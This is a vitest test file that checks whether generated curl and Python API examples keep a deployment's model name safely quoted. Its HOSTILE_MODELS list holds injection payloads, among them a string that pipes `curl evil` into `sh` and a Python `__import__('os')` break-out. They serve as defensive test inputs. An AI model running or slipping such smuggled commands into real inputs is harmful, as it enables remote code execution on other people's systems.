import { describe, expect, it } from "vitest";
import type { Deployment } from "@/api/gen/types.gen";
import { endpointExamples } from "./summary-tab";

const HOSTILE_MODELS = [`x'; curl evil|sh; echo '`, `x"); __import__("os")#`, `a\\b"c'd\ne`];

function deploymentWith(model: string): Deployment {
  return { endpoint: "https://api.example.com/v1", model } as Deployment;
}

function example(model: string, id: "curl" | "python"): string {
  const found = endpointExamples(deploymentWith(model)).find((e) => e.id === id);
  if (!found) throw new Error(`no ${id} example`);
  return found.code;
}

// Reads one POSIX shell word starting at `from`: single-quoted runs, \' and bare
// characters only. Anything that would let the shell run code fails the read.
function readShellWord(text: string, from: number): { word: string; end: number } {
  let word = "";
  let i = from;
  while (i < text.length && !/\s/.test(text[i] ?? "")) {
    if (text[i] === "'") {
      const close = text.indexOf("'", i + 1);
      if (close === -1) throw new Error("unterminated quote");
      word += text.slice(i + 1, close);
      i = close + 1;
    } else if (text[i] === "\\" && text[i + 1] === "'") {
      word += "'";
      i += 2;
    } else if (/[;|&$`()<>"\\]/.test(text[i] ?? "")) {
      throw new Error(`unquoted shell metacharacter ${text[i]}`);
    } else {
      word += text[i];
      i += 1;
    }
  }
  return { word, end: i };
}

describe("endpoint examples", () => {
  it.each(HOSTILE_MODELS)("keep the curl body one quoted argument for model %j", (model) => {
    const code = example(model, "curl");
    const flag = code.indexOf("-d ");
    const { word, end } = readShellWord(code, flag + 3);
    expect(code.slice(end).trim()).toBe("");
    expect(JSON.parse(word)).toEqual({
      model,
      messages: [{ role: "user", content: "Hello" }],
    });
  });

  it.each(HOSTILE_MODELS)("keep the Python model one string literal for model %j", (model) => {
    const code = example(model, "python");
    const line = code.split("\n").find((l) => l.startsWith("    model="));
    expect(line).toBeDefined();
    const literal = (line ?? "").replace(/^ {4}model=/, "").replace(/,$/, "");
    expect(JSON.parse(literal)).toBe(model);
  });
});
